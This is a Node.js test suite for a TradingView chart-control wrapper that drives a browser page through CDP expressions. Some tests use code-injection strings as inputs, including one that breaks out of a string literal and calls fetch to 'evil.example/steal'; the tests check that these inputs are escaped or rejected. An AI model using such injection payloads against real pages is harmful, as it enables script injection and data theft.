import test from "node:test";
import assert from "node:assert/strict";
import { createHash, webcrypto } from "node:crypto";
import vm from "node:vm";
import { TradingView } from "../../build/tradingview.js";
import { summarizeMovingAverages, SMA_TEN_STUDY_ID } from "../../build/movingAverageContext.js";

/** Fake CdpClient that records expressions instead of talking to a page. */
function fakeCdp(result = {}) {
  const calls = [];
  return {
    calls,
    evaluate(expression) {
      calls.push(expression);
      return Promise.resolve(result);
    },
  };
}

test("moving-average snapshot reads only bounded public metadata and plot-ID keyed values", async () => {
  const cdp=fakeCdp(), tv=new TradingView(cdp);
  assert.throws(()=>tv.getMovingAverageStudies(1001,0),/count/);
  assert.throws(()=>tv.getMovingAverageStudies(20,-1),/chartIndex/);
  assert.throws(()=>tv.getMovingAverageStudies(20,undefined),/chartIndex/);
  await tv.getMovingAverageStudies(3,1);
  const script=cdp.calls[0], inputs=[{id:"in_0",value:20},{id:"text",value:"PRIVATE SOURCE"},{id:"pineId",value:"PRIVATE ID"}];
  const source={id:()=>"s1",metaInfo:()=>({id:"Script$PUB;kWRFasqqymAq56dUJNmDbMqN55wBFWPa@tv-scripting",plots:[{id:"plot_0",type:"line"}],styles:{plot_0:{title:"SMA #1"}}}),
    properties:()=>({childs:()=>({styles:{childs:()=>({plot_0:{state:()=>({visible:true,display:15,private:"PRIVATE STYLE"})}})}})}),offset:()=>0,
    data:()=>({_items:[{value:[1577836800,100]},{value:[1577840400,NaN]}]})};
  const chart={symbol:()=>"OANDA:EURUSD",resolution:()=>"60",getAllStudies:()=>[{id:"s1",name:"Simple Moving Averages"}],chartModel:()=>({dataSources:()=>[source]}),
    getStudyById:()=>({getInputValues:()=>inputs,getInputsInfo:()=>[{id:"in_0",name:"SMA #1",type:"integer"}],isVisible:()=>true,hasError:()=>false})};
  const run=()=>JSON.parse(JSON.stringify(vm.runInNewContext(script,{window:{TradingViewApi:{chart:i=>{assert.equal(i,1);return chart;}}}})));
  const result=run();
  assert.equal(result.chartIndex,1); assert.equal(result.symbol,"OANDA:EURUSD");
  assert.deepEqual(result.studies[0].inputs,[{id:"in_0",name:"SMA #1",type:"integer",value:20}]);
  assert.deepEqual(result.studies[0].bars[0].values,{plot_0:100});
  assert.equal(result.studies[0].bars[1].values.plot_0,null);
  assert.equal(JSON.stringify(result).includes("PRIVATE"),false);
  inputs.push({id:"future_internal_source",value:"PRIVATE NEW INTERNAL VALUE"});
  const unknownInput=run();
  assert.equal(JSON.stringify(unknownInput).includes("PRIVATE"),false,"unknown input values must not cross CDP");
  assert.match(unknownInput.studies[0].error,/unavailable/);
  inputs.pop();
  const saved=source.metaInfo; source.metaInfo=()=>({...saved(),id:"different@tv-scripting"});
  assert.equal(run().studies.length,0); assert.equal(run().unmappedStudies.length,1);
  chart.getAllStudies=()=>Array.from({length:65},(_,i)=>({id:`s${i}`,name:"x"}));
  assert.throws(run,/too many studies/);
});

test("all twenty interleaved SMA/colorer columns flow through snapshot extraction into ten correct summaries", async()=>{
  const native=Array.from({length:13},(_,i)=>({time:1577836800+i*3600,timeIso:new Date((1577836800+i*3600)*1000).toISOString(),
    open:100+i,high:101+i,low:99+i,close:100+i,volume:null}));
  const inputs=Array.from({length:10},(_,i)=>[{id:`in_${2*i}`,name:`SMA #${i+1}`,type:"integer",value:i+1},
    {id:`in_${2*i+1}`,name:`SMA Source #${i+1}`,type:"source",value:"close"}]).flat().reverse();
  const plots=Array.from({length:20},(_,i)=>({id:`plot_${i}`,type:i%2?"colorer":"line"}));
  const meta={id:SMA_TEN_STUDY_ID,plots,styles:Object.fromEntries(plots.map((p,i)=>[p.id,{title:i%2?p.id:`SMA #${i/2+1}`}]))};
  const source={id:()=>"ten",metaInfo:()=>meta,offset:()=>0,properties:()=>({childs:()=>({styles:{childs:()=>Object.fromEntries(plots.map(p=>[p.id,{state:()=>({visible:true,display:15})}]))}})}),
    data:()=>({_items:native.map((b,i)=>({value:[b.time,...plots.map((p,j)=>j%2?999999:i<j/2?null:100+i-j/4)]}))})};
  const chart={symbol:()=>"OANDA:EURUSD",resolution:()=>"60",getAllStudies:()=>[{id:"ten",name:"Simple Moving Averages"}],chartModel:()=>({dataSources:()=>[source]}),
    getStudyById:()=>({getInputValues:()=>inputs,getInputsInfo:()=>inputs,isVisible:()=>true,hasError:()=>false})};
  const tv=new TradingView({evaluate:async expression=>JSON.parse(JSON.stringify(vm.runInNewContext(expression,{window:{TradingViewApi:{chart:()=>chart}}})))});
  const snapshot=await tv.getMovingAverageStudies(13,0);
  const r=summarizeMovingAverages({symbol:chart.symbol(),resolution:"60",count:13,bars:native},snapshot,chart.symbol(),"60",new Date("2020-01-03T00:00:00Z"));
  assert.equal(r.status,"complete");assert.equal(r.moving_averages.length,10);
  for(const [i,row] of r.moving_averages.entries()) {
    assert.equal(row.settings.period,i+1);assert.equal(row.plot_id,`plot_${2*i}`);
    assert.equal(row.value,111-i/2);assert.equal(row.previous_value,110-i/2);
    assert.equal(row.verification.status,"matched_native_ohlcv_sma");assert.equal(row.slope.price_change,1);
  }
  assert.equal(JSON.stringify(snapshot).includes("999999"),false,"colorers must never be emitted as value columns");
});

test("setSymbol embeds the symbol as a JSON string literal (no code injection)", async () => {
  const cdp = fakeCdp({ symbol: "X", resolution: "1D" });
  const tv = new TradingView(cdp);
  const hostile = `BTC"); fetch("https://evil.example/steal"); ("`;
  await tv.setSymbol(hostile);

  const expr = cdp.calls[0];
  // the hostile payload must appear only in its escaped JSON form
  assert.ok(expr.includes(JSON.stringify(hostile)), "payload should be JSON-escaped");
  assert.ok(!expr.includes(`("${hostile}"`), "raw payload must not be spliced into code");
  // sanity: the escaped form neutralizes the quote that would break out of the literal
  assert.ok(!expr.includes(`BTC");`));
});

test("setResolution rejects strings that are not resolution-shaped", async () => {
  const tv = new TradingView(fakeCdp());
  for (const bad of ["", "1); hack(", "abc", "1D'; drop", "60m2"]) {
    assert.throws(() => tv.setResolution(bad), /resolution must look like/, bad);
  }
});

test("setResolution accepts typical TradingView resolutions", async () => {
  const cdp = fakeCdp({ symbol: "X", resolution: "1D" });
  const tv = new TradingView(cdp);
  for (const ok of ["1", "5", "15", "60", "240", "1D", "1W", "1M", "D", "W"]) {
    await tv.setResolution(ok);
  }
  assert.equal(cdp.calls.length, 10);
});

test("setResolution targets an explicit chart index", async () => {
  const cdp = fakeCdp({ symbol: "X", resolution: "15" });
  const tv = new TradingView(cdp);
  await tv.setResolution("15", 1);
  assert.match(cdp.calls[0], /window\.TradingViewApi\.chart\(1\)/);
  assert.throws(() => tv.setResolution("15", -1), /chartIndex must be/);
  assert.throws(() => tv.setResolution("15", 1.5), /chartIndex must be/);
});

test("setSymbol rejects empty input", () => {
  const tv = new TradingView(fakeCdp());
  assert.throws(() => tv.setSymbol(""), /non-empty/);
  assert.throws(() => tv.setSymbol("   "), /non-empty/);
});

test("setSymbol targets an explicit chart index", async () => {
  const cdp = fakeCdp({ symbol: "OANDA:EURUSD", resolution: "60", changed: true, bars: 10 });
  const tv = new TradingView(cdp);
  await tv.setSymbol("OANDA:EURUSD", 2);
  assert.ok(cdp.calls[0].includes("window.TradingViewApi.chart(2)"));
});

function chartSwitchFixture(mode = "ready") {
  const original = { symbol: "OANDA:EURUSD", resolution: "60" };
  let visible = { ...original };
  let native = { ...original };
  let turnaround = 0;
  let loading = false;
  let complete = true;
  let count = 4;
  let clock = 0;
  let replaced = false;
  let active = mode === "other-pane-active" ? 0 : 1;
  const calls = [];
  const tasks = [];
  const schedule = (fn, delay) => {
    const entry = { fn, at: clock + delay, cancelled: false };
    tasks.push(entry);
    return entry;
  };
  const delegate = () => {
    const listeners = new Map();
    return {
      subscribe: (key, fn) => listeners.set(key, fn),
      unsubscribe: (key) => listeners.delete(key),
      fire: () => { for (const fn of listeners.values()) fn(); },
      count: () => listeners.size,
    };
  };
  const cleared = delegate();
  const completed = delegate();
  const events = { cleared: () => cleared, completed: () => completed };
  const bars = { size: () => count, get _items() { return count === null ? undefined : Array(count).fill({ value: [1] }); } };
  const source = {
    _instanceId: mode === "no-native" ? "" : "series-1",
    turnaround: () => "run-" + turnaround,
    get _resolution() { return native.resolution; },
    data: () => ({ bars: () => bars }),
  };
  const series = {
    _seriesSource: source, bars: () => bars, dataEvents: () => events,
    interval: () => native.resolution, symbolInfo: () => ({ full_name: native.symbol }),
    isCompleted: () => complete, isLoading: () => loading,
  };
  const model = { mainSeries: () => series };
  const apply = (kind, requested, options) => {
    calls.push([kind, requested]);
    // TradingView selects the switched pane unless doNotActivateChart is set.
    if (typeof options !== "object" || options.doNotActivateChart !== true) active = 1;
    const dataReady = typeof options === "function" ? options : options.dataReady;
    const rollback = requested === original[kind];
    visible[kind] = kind === "symbol" && !requested.includes(":") ? "OANDA:" + requested.toUpperCase() : requested;
    if (!rollback && mode === "wrong-symbol") visible.symbol = "OTHER:USDJPY";
    turnaround++;
    const latest = turnaround;
    if (mode !== "no-callback") dataReady?.();
    if (!rollback && mode === "replaced") {
      replaced = true;
      return Promise.resolve(true);
    }
    if (!rollback && (mode === "stale" || mode === "rollback-empty")) return Promise.resolve(true);
    loading = true;
    complete = false;
    if (rollback || mode !== "no-clear") schedule(() => {
      if (latest !== turnaround) return;
      count = 0;
      cleared.fire();
    }, 200);
    schedule(() => {
      if (latest !== turnaround) return;
      native = { ...visible };
      if (!rollback && mode === "wrong-series") native[kind] = original[kind];
      count = !rollback && mode === "unknown" ? null
        : (!rollback && (mode === "empty" || mode === "completion-before-bars")) ||
          (rollback && mode === "rollback-empty") ? 0 : 7;
      loading = false;
      complete = true;
      completed.fire();
    }, 400);
    if (!rollback && mode === "completion-before-bars") schedule(() => {
      if (latest === turnaround) count = 7;
    }, 500);
    return Promise.resolve(true);
  };
  const chart = {
    symbol: () => visible.symbol, resolution: () => visible.resolution, chartModel: () => model,
    setSymbol: (...args) => apply("symbol", ...args), setResolution: (...args) => apply("resolution", ...args),
  };
  const api = { chart: (index) => { assert.equal(index, 1); return replaced ? {} : chart; },
    activeChart: () => chart, activeChartIndex: () => active, layoutName: () => "workspace" };
  if (mode === "current-loading") {
    loading = true;
    complete = false;
    schedule(() => { loading = false; complete = true; count = 7; }, 400);
  }
  const evaluate = async (expr) => {
    let settled = false;
    const outcome = Promise.resolve(vm.runInNewContext(expr, {
      window: { TradingViewApi: api },
      performance: { now: () => clock },
      Date: { now: () => clock },
      setTimeout: schedule,
      clearTimeout: (task) => { if (task) task.cancelled = true; },
    }));
    outcome.then(() => { settled = true; }, () => { settled = true; });
    for (let i = 0; i < 500 && !settled; i++) {
      for (let n = 0; n < 10; n++) await Promise.resolve();
      if (settled) break;
      tasks.sort((a, b) => a.at - b.at);
      const next = tasks.shift();
      if (next && !next.cancelled) { clock = next.at; next.fn(); }
    }
    assert.equal(settled, true, "the switch must settle within the test clock");
    return await outcome;
  };
  return { tv: new TradingView({ evaluate }), calls, clock: () => clock, active: () => active,
    listeners: () => cleared.count() + completed.count(), display: () => ({ ...visible }) };
}

test("switch waits for the new native generation even when an early callback sees old positive bars", async () => {
  for (const [method, target, field, resolved] of [
    ["setSymbol", "GBPUSD", "symbol", "OANDA:GBPUSD"],
    ["setResolution", "D", "resolution", "D"],
  ]) {
    const fx = chartSwitchFixture();
    const out = await fx.tv[method](target, 1);
    assert.equal(out[field], resolved);
    assert.equal(out.changed, true);
    assert.equal(out.bars, 7);
    assert.equal(out.dataReady, true);
    assert.ok(fx.clock() >= 400);
    assert.equal(fx.listeners(), 0);
  }
});

test("switch rejects and restores when the next native data is stale, empty, unreadable or unbound", async () => {
  for (const mode of ["stale", "empty", "unknown", "wrong-series", "no-clear", "completion-before-bars"]) {
    for (const [method, target, kind, original] of [
      ["setSymbol", "GBPUSD", "symbol", "OANDA:EURUSD"],
      ["setResolution", "15", "resolution", "60"],
    ]) {
      const fx = chartSwitchFixture(mode);
      await assert.rejects(fx.tv[method](target, 1), err =>
        /readiness could not be verified/.test(err.message) && err.rollbackVerified === true, mode);
      assert.deepEqual(fx.calls, [[kind, target], [kind, original]], mode);
      assert.deepEqual(fx.display(), { symbol: "OANDA:EURUSD", resolution: "60" }, mode);
      assert.ok(fx.clock() >= 8400, mode);
      assert.equal(fx.listeners(), 0, mode);
    }
  }
});

test("switch keeps 1440 minutes and 1D distinct and without the callback uses native completion", async () => {
  const fx = chartSwitchFixture("no-callback");
  assert.equal((await fx.tv.setResolution("1440", 1)).resolution, "1440");
  const daily = await fx.tv.setResolution("D", 1);
  assert.equal(daily.changed, true);
  assert.equal(daily.dataReady, true);
  assert.equal(daily.note, undefined);
  const same = await fx.tv.setResolution("1D", 1);
  assert.equal(same.changed, false);
  assert.equal(same.dataReady, true);
  assert.deepEqual(fx.calls, [["resolution", "1440"], ["resolution", "D"]]);
});

test("switch verifies a current loading pane without writing and offers display-only opt-out", async () => {
  const loading = chartSwitchFixture("current-loading");
  const ready = await loading.tv.setResolution("60", 1);
  assert.equal(ready.changed, false);
  assert.equal(ready.dataReady, true);
  assert.equal(ready.bars, 7);
  assert.deepEqual(loading.calls, []);

  const display = chartSwitchFixture("stale");
  const result = await display.tv.setSymbol("GBPUSD", 1, { waitForData: false });
  assert.equal(result.symbol, "OANDA:GBPUSD");
  assert.equal(result.dataReady, false);
  assert.equal(result.bars, null);
  assert.ok(display.clock() < 400);
  assert.equal(display.listeners(), 0);
});

test("a switch selects its pane, which closed chart snapshots rely on to restore the selection", async () => {
  const fx = chartSwitchFixture("other-pane-active");
  assert.equal(fx.active(), 0);
  const out = await fx.tv.setResolution("D", 1);
  assert.equal(out.dataReady, true);
  assert.equal(fx.active(), 1);
});

test("a switch that fails before writing reports no pending write, so earlier steps can be restored", async () => {
  const fx = chartSwitchFixture("no-native");
  await assert.rejects(fx.tv.setSymbol("GBPUSD", 1), err =>
    /native series generation or bar store is unavailable/.test(err.message) && err.rollbackVerified === true &&
    !/restored/.test(err.message));
  assert.deepEqual(fx.calls, []);
  assert.equal(fx.listeners(), 0);
  assert.equal(fx.display().symbol, "OANDA:EURUSD");
});

test("switch cannot verify restoration on a replaced pane or with an empty restored series", async () => {
  const fx = chartSwitchFixture("replaced");
  await assert.rejects(fx.tv.setSymbol("GBPUSD", 1), err =>
    /pane or layout changed/.test(err.message) && err.rollbackVerified === false);
  assert.deepEqual(fx.calls, [["symbol", "GBPUSD"]]);
  assert.equal(fx.listeners(), 0);

  const empty = chartSwitchFixture("rollback-empty");
  await assert.rejects(empty.tv.setSymbol("GBPUSD", 1), err =>
    /chart restoration could not be verified/.test(err.message) && err.rollbackVerified === false);
  assert.deepEqual(empty.calls, [["symbol", "GBPUSD"], ["symbol", "OANDA:EURUSD"]]);
  assert.equal(empty.display().symbol, "OANDA:EURUSD");
  assert.equal(empty.listeners(), 0);
});

test("Bar Replay status is read-only and normalizes watched values", async () => {
  const cdp = fakeCdp({ available: true, started: false });
  const result = await new TradingView(cdp).getReplayStatus();
  assert.equal(result.available, true);
  const expr = cdp.calls[0];
  assert.match(expr, /replay\.currentDate\(\)/);
  assert.match(expr, /typeof value\.value === "function"/);
  assert.doesNotMatch(expr, /replay\.(?:buy|sell|closePosition)\(/);
});

test("startReplay validates and context-binds the requested historical instant", async () => {
  const tv = new TradingView(fakeCdp());
  assert.throws(
    () => tv.startReplay({ startAt: "not-a-date", expectedSymbol: "OANDA:EURUSD", expectedResolution: "60" }),
    /valid ISO-8601/,
  );
  assert.throws(
    () => tv.startReplay({ startAt: "2999-01-01T00:00:00.000Z", expectedSymbol: "OANDA:EURUSD", expectedResolution: "60" }),
    /must be in the past/,
  );
  assert.throws(
    () => tv.startReplay({ startAt: "2025-01-01T00:00:00.000Z", expectedSymbol: "", expectedResolution: "60" }),
    /expectedSymbol/,
  );

  const cdp = fakeCdp({ requestedStartAt: "2025-01-01T00:00:00.000Z", status: {} });
  const hostile = `OANDA:EURUSD"); fetch("https://evil.example/steal"); ("`;
  await new TradingView(cdp).startReplay({
    startAt: "2025-01-01T00:00:00.000Z",
    expectedSymbol: hostile,
    expectedResolution: "60",
  });
  const expr = cdp.calls[0];
  assert.ok(expr.includes(JSON.stringify(hostile)));
  assert.ok(!expr.includes(`const expectedSymbol = "${hostile}"`));
  assert.doesNotMatch(expr, /replay\.(?:buy|sell|closePosition)\(/);
  assert.match(expr, /active chart symbol does not match expectedSymbol/);
  assert.match(expr, /replay\.selectDate\(1735689600000\)/);
  assert.match(expr, /Bar Replay did not start within 20 seconds/);
  assert.match(expr, /await replay\.stopReplay\(\)/);
  assert.match(expr, /and cleanup also failed/);
});

test("startReplay cleans up a partially opened toolbar when date selection fails", async () => {
  let expr = "";
  const cdp = { evaluate: async (value) => { expr = value; return {}; } };
  await new TradingView(cdp).startReplay({
    startAt: "2025-01-01T00:00:00.000Z",
    expectedSymbol: "OANDA:EURUSD",
    expectedResolution: "60",
  });
  const state = { toolbar: false, started: false };
  let stopCalls = 0;
  const watched = (read) => ({ value: read });
  const replay = {
    currentDate: () => watched(() => null),
    getReplaySelectedDate: () => watched(() => null),
    replayResolutions: () => watched(() => []),
    currentReplayResolution: () => watched(() => null),
    autoReplayResolution: () => watched(() => "60"),
    isReplayAvailable: () => watched(() => true),
    isReplayToolbarVisible: () => watched(() => state.toolbar),
    isReplayStarted: () => watched(() => state.started),
    isReadyToPlay: () => watched(() => false),
    isAutoplayStarted: () => watched(() => false),
    isJumpToBarModeEnabled: () => watched(() => false),
    autoplayDelay: () => 1000,
    selectDate: async () => {
      state.toolbar = true;
      throw new Error("select failed");
    },
    stopReplay: async () => {
      stopCalls += 1;
      state.toolbar = false;
      state.started = false;
    },
  };
  const context = {
    window: {
      TradingViewApi: {
        replayApi: async () => replay,
        activeChart: () => ({ symbol: () => "OANDA:EURUSD", resolution: () => "60" }),
        activeChartIndex: () => 0,
      },
    },
    Date,
    setTimeout,
  };
  await assert.rejects(vm.runInNewContext(expr, context), /select failed/);
  assert.equal(stopCalls, 1);
  assert.equal(state.toolbar, false);
});

test("startReplay waits for the selected date and cursor to agree on the requested pane", async () => {
  const cdp = fakeCdp({});
  const tv = new TradingView(cdp);
  const requested = Date.parse("2025-01-01T00:00:00.000Z");
  await tv.startReplay({ startAt: new Date(requested).toISOString(),
    expectedSymbol: "OANDA:EURUSD", expectedResolution: "5", chartIndex: 1 });
  const chart = { symbol: () => "OANDA:EURUSD", resolution: () => "5" };
  let index = 1;
  let selected = null;
  let cursor = Date.parse("2025-08-01T00:00:00.000Z");
  let stopCalls = 0;
  let waits = 0;
  const replay = {
    currentDate: () => cursor, getReplaySelectedDate: () => selected, replayResolutions: () => ["5"],
    currentReplayResolution: () => "5", autoReplayResolution: () => "5", autoplayDelay: () => 1000,
    isReplayAvailable: () => true, isReplayToolbarVisible: () => selected !== null,
    isReplayStarted: () => selected !== null, isReadyToPlay: () => selected !== null,
    isJumpToBarModeEnabled: () => false, isAutoplayStarted: () => false,
    selectDate: async (time) => { selected = time; },
    stopReplay: async () => { stopCalls++; },
  };
  const context = { Date, window: { TradingViewApi: {
    activeChart: () => chart, activeChartIndex: () => index, replayApi: async () => replay,
  } }, setTimeout: (fn) => { waits++; cursor = requested; queueMicrotask(fn); } };
  const result = await vm.runInNewContext(cdp.calls[0], context);
  assert.equal(waits, 1);
  assert.equal(result.status.currentTime, requested);
  assert.equal(stopCalls, 0);
  index = 0;
  selected = null;
  await assert.rejects(vm.runInNewContext(cdp.calls[0], context), /active chart index/);
  assert.equal(selected, null);
});

test("stepReplay is bounded, paused-only, and verifies time advancement", async () => {
  const tv = new TradingView(fakeCdp());
  for (const bad of [0, 101, 1.5]) assert.throws(() => tv.stepReplay(bad), /steps must be/);
  const cdp = fakeCdp({ requestedSteps: 3, completedSteps: 3, reachedEnd: false });
  await new TradingView(cdp).stepReplay(3);
  const expr = cdp.calls[0];
  assert.match(expr, /pause Bar Replay autoplay before stepping/);
  assert.match(expr, /await replay\.doStep\(\)/);
  assert.match(expr, /current\.currentTime !== prior/);
  assert.doesNotMatch(expr, /replay\.(?:buy|sell|closePosition|toggleAutoplay)\(/);
});

test("stopReplay closes the toolbar and verifies real-time mode", async () => {
  const cdp = fakeCdp({ changed: true, before: {}, after: {} });
  await new TradingView(cdp).stopReplay();
  const expr = cdp.calls[0];
  assert.match(expr, /await replay\.stopReplay\(\)/);
  assert.match(expr, /Bar Replay did not stop within 10 seconds/);
  assert.doesNotMatch(expr, /replay\.(?:buy|sell|closePosition)\(/);
});

test("getOhlcv bars carry timeIso and a forming flag heuristic", async () => {
  const cdp = fakeCdp({ symbol: "X", resolution: "1D", count: 0, bars: [] });
  const tv = new TradingView(cdp);
  await tv.getOhlcv(5);
  const expr = cdp.calls[0];
  assert.ok(expr.includes("toISOString()"), "bars must include ISO time");
  assert.ok(expr.includes("bar.forming = true"), "last forming bar must be flagged");
  // minutes, seconds, day, week, month resolutions must all be handled
  assert.ok(expr.includes("{ S: 1, D: 86400, W: 604800, M: 2592000 }"));
});

test("getIndicatorValues bars carry timeIso", async () => {
  const cdp = fakeCdp([]);
  const tv = new TradingView(cdp);
  await tv.getIndicatorValues({ count: 3 });
  assert.ok(cdp.calls[0].includes("toISOString()"));
});

test("getChartContext exposes study ids alongside names", async () => {
  const cdp = fakeCdp({ charts: [] });
  const tv = new TradingView(cdp);
  await tv.getChartContext();
  assert.ok(
    cdp.calls[0].includes("({ id: s.id, name: s.name })"),
    "studies must include the id used by get_indicator_* tools",
  );
});

test("getOhlcv validates count and chartIndex before touching the page", () => {
  const cdp = fakeCdp();
  const tv = new TradingView(cdp);
  assert.throws(() => tv.getOhlcv(NaN), /count must be/);
  assert.throws(() => tv.getOhlcv(0), /count must be/);
  assert.throws(() => tv.getOhlcv(-5), /count must be/);
  assert.throws(() => tv.getOhlcv(Infinity), /count must be/);
  assert.throws(() => tv.getOhlcv(10, 1.5), /chartIndex must be/);
  assert.throws(() => tv.getOhlcv(10, -1), /chartIndex must be/);
  assert.throws(() => tv.getOhlcv(10, "1); hack("), /chartIndex must be/);
  assert.equal(cdp.calls.length, 0, "no expression should reach the page");
});

test("getOhlcv floors fractional counts and targets the right chart", async () => {
  const cdp = fakeCdp({ symbol: "X", resolution: "1D", count: 0, bars: [] });
  const tv = new TradingView(cdp);
  await tv.getOhlcv(10.9, 1);
  const expr = cdp.calls[0];
  assert.ok(expr.includes("slice(-10)"), "fractional count should floor");
  assert.ok(expr.includes("api.chart(1)"), "should target chart 1");

  await tv.getOhlcv(5);
  assert.ok(cdp.calls[1].includes("api.activeChart()"), "default is active chart");
});

test("getIndicatorValues validates studyId, count and chartIndex before touching the page", () => {
  const cdp = fakeCdp();
  const tv = new TradingView(cdp);
  for (const badId of ['"); hack(); ("', "a b", "x".repeat(65), "évil", ""]) {
    assert.throws(() => tv.getIndicatorValues({ studyId: badId }), /studyId must match/, badId);
  }
  assert.throws(() => tv.getIndicatorValues({ count: 0 }), /count must be/);
  assert.throws(() => tv.getIndicatorValues({ count: NaN }), /count must be/);
  assert.throws(() => tv.getIndicatorValues({ chartIndex: -1 }), /chartIndex must be/);
  assert.equal(cdp.calls.length, 0, "no expression should reach the page");
});

test("getIndicatorValues normalizes and embeds the plot filter, or disables it entirely", async () => {
  const cdp = fakeCdp([]);
  const tv = new TradingView(cdp);
  await tv.getIndicatorValues({ studyId: "mlahPw", count: 2000, plotTitles: ["  Total OI ", "OPEN_INTEREST"] });
  const expr = cdp.calls[0];
  // Titles are matched case-insensitively on the trimmed value, so the filter is normalized once
  // here rather than repeatedly inside the page.
  assert.ok(expr.includes('const plotFilter = ["total oi","open_interest"]'),
    "normalized filter should be embedded as a JSON literal");
  assert.ok(expr.includes("out.plots = selected.map"), "only selected plots may be described");
  assert.ok(expr.includes("for (const k of selected)"), "only selected plots may be read into values");

  await tv.getIndicatorValues({ studyId: "mlahPw", count: 5 });
  assert.ok(cdp.calls[1].includes("const plotFilter = null"),
    "an absent filter must not narrow anything");
});

test("getIndicatorValues rejects an empty plot filter before touching the page", () => {
  const cdp = fakeCdp();
  const tv = new TradingView(cdp);
  assert.throws(() => tv.getIndicatorValues({ plotTitles: [] }), /at least one plot/);
  assert.equal(cdp.calls.length, 0, "no expression should reach the page");
});

test("getIndicatorValues embeds studyId as a JSON literal and honors options", async () => {
  const cdp = fakeCdp([]);
  const tv = new TradingView(cdp);
  await tv.getIndicatorValues({ studyId: "mlahPw", count: 5.9, chartIndex: 1, includeAllPlots: true });
  const expr = cdp.calls[0];
  assert.ok(expr.includes('"mlahPw"'), "studyId should be quoted");
  assert.ok(expr.includes("const maxBars = 5"), "fractional count should floor");
  assert.ok(expr.includes("api.chart(1)"), "should target chart 1");
  assert.ok(expr.includes("const includeAllPlots = true"));

  await tv.getIndicatorValues();
  const expr2 = cdp.calls[1];
  assert.ok(expr2.includes("const studyIdFilter = null"), "default is all studies");
  assert.ok(expr2.includes("api.activeChart()"), "default is active chart");
  assert.ok(expr2.includes("const includeAllPlots = false"));
});

test("getIndicatorValues excludes plotcandle's ohlc_* mirror plots by default", async () => {
  const cdp = fakeCdp([]);
  const tv = new TradingView(cdp);
  await tv.getIndicatorValues();
  const expr = cdp.calls[0];
  assert.ok(expr.includes("/^ohlc_/"), "ohlc_* plot types must be treated as noise");
  assert.ok(
    expr.includes('type === "alertcondition"') && expr.includes('type === "textcolor"'),
    "existing noise types must still be excluded",
  );
});

test("getIndicatorInputs validates ids and always excludes Pine-internal inputs", async () => {
  const cdp = fakeCdp([]);
  const tv = new TradingView(cdp);
  assert.throws(() => tv.getIndicatorInputs({ studyId: '1"; steal()' }), /studyId must match/);
  assert.equal(cdp.calls.length, 0);

  await tv.getIndicatorInputs({ studyId: "XfUjdm" });
  const expr = cdp.calls[0];
  for (const hidden of ["text", "pineId", "pineVersion", "pineFeatures"]) {
    assert.ok(expr.includes(`"${hidden}"`), `HIDDEN set must contain ${hidden}`);
  }
  assert.ok(expr.includes("truncated"), "long string values must be truncated");
});

test("setIndicatorInput validates before touching the page", () => {
  const cdp = fakeCdp();
  const tv = new TradingView(cdp);
  assert.throws(() => tv.setIndicatorInput('"); hack(', [{ id: "in_0", value: 1 }]), /studyId must match/);
  assert.throws(() => tv.setIndicatorInput("st1", []), /non-empty array/);
  assert.throws(() => tv.setIndicatorInput("st1", Array(21).fill({ id: "in_0", value: 1 })), /at most 20/);
  assert.throws(() => tv.setIndicatorInput("st1", [{ id: '"); hack(', value: 1 }]), /invalid input id/);
  assert.throws(() => tv.setIndicatorInput("st1", [{ id: "pineId", value: "x" }]), /internal.*cannot be set/);
  assert.throws(() => tv.setIndicatorInput("st1", [{ id: "text", value: "x" }]), /internal.*cannot be set/);
  assert.throws(
    () => tv.setIndicatorInput("st1", [{ id: "in_0", value: { nested: true } }]),
    /must be a number, string or boolean/,
  );
  assert.throws(() => tv.setIndicatorInput("st1", [{ id: "in_0", value: 1 }], { chartIndex: -1 }), /chartIndex must be/);
  assert.equal(cdp.calls.length, 0, "no expression should reach the page");
});

test("setIndicatorInput writes via the generic study API and verifies the id exists first", async () => {
  const cdp = fakeCdp({ studyId: "st1", applied: [{ id: "in_0", name: "Length", value: 14 }] });
  const tv = new TradingView(cdp);
  await tv.setIndicatorInput("st1", [{ id: "in_0", value: 14 }], { chartIndex: 1 });
  const expr = cdp.calls[0];
  assert.ok(expr.includes('"st1"'), "studyId quoted as JSON");
  assert.ok(expr.includes("api.chart(1)"), "should target chart 1");
  assert.ok(expr.includes("studyApi.setInputValues(inputs)"), "must use the generic study setter");
  assert.ok(expr.includes("has no input with id"), "unknown ids must be rejected on the page too");
  assert.ok(!/save|delete|method:\s*["']POST/.test(expr), "must never write to pine-facade");

  await tv.setIndicatorInput("st1", [{ id: "in_0", value: 14 }]);
  assert.ok(cdp.calls[1].includes("api.activeChart()"), "default is active chart");
});

/**
 * Execute the setIndicatorInput page expression under a virtual clock so the
 * settle loop's timing can be tested without real waits. `reportAt` is a list
 * of [virtualMs, reportId] describing when activeStrategyReportData swaps its
 * identity; `loadingUntil` keeps studyApi.isLoading() true before that time.
 * Returns the expression result plus the virtual time at which it read the
 * inputs back (i.e. when the settle loop declared the recalculation finished).
 */
async function runSettleLoop(inputs, { reportAt = [], loadingUntil = 0 } = {}) {
  let expr;
  const cdp = { evaluate: (e) => ((expr = e), Promise.resolve({})) };
  await new TradingView(cdp).setIndicatorInput("st1", inputs);

  let now = 0;
  let settledAt = null;
  let inputReads = 0;
  const studyApi = {
    getInputValues() {
      inputReads += 1;
      if (inputReads > 1) settledAt = now; // second read happens after the settle loop
      return inputs.map((inp) => ({ id: inp.id, value: inp.value }));
    },
    setInputValues() {},
    getInputsInfo: () => [],
    isLoading: () => now < loadingUntil,
  };
  const bt = {
    activeStrategyReportData: {
      value() {
        let report = "r0";
        for (const [t, id] of reportAt) if (now >= t) report = id;
        return report;
      },
    },
  };
  const context = vm.createContext({
    window: {
      TradingViewApi: {
        activeChart: () => ({ getStudyById: () => studyApi }),
        backtestingStrategyApi: async () => bt,
      },
    },
    Date: { now: () => now },
    setTimeout: (fn, ms) => {
      now += ms;
      queueMicrotask(fn);
    },
  });
  const result = await vm.runInContext(expr, context);
  return { settledAt, result };
}

test("setIndicatorInput multi-input settle outlasts a lagging second recalculation", async () => {
  // Regression for the race observed 2026-07-10: two inputs changed in one
  // call, the first recalc swapped the report at 500ms, the final one only at
  // 1800ms. The old 1000ms quiet window settled at ~1750ms and handed back
  // the intermediate (stale) strategy report.
  const { settledAt, result } = await runSettleLoop(
    [{ id: "in_0", value: 20 }, { id: "in_1", value: 20 }],
    { reportAt: [[500, "r1"], [1800, "r2"]] },
  );
  assert.ok(settledAt >= 1800, `must settle after the final recalc, settled at ${settledAt}ms`);
  assert.equal(result.settled, true, "a clean settle must be reported as settled");
  assert.equal(result.warning, undefined, "a clean settle must carry no warning");
});

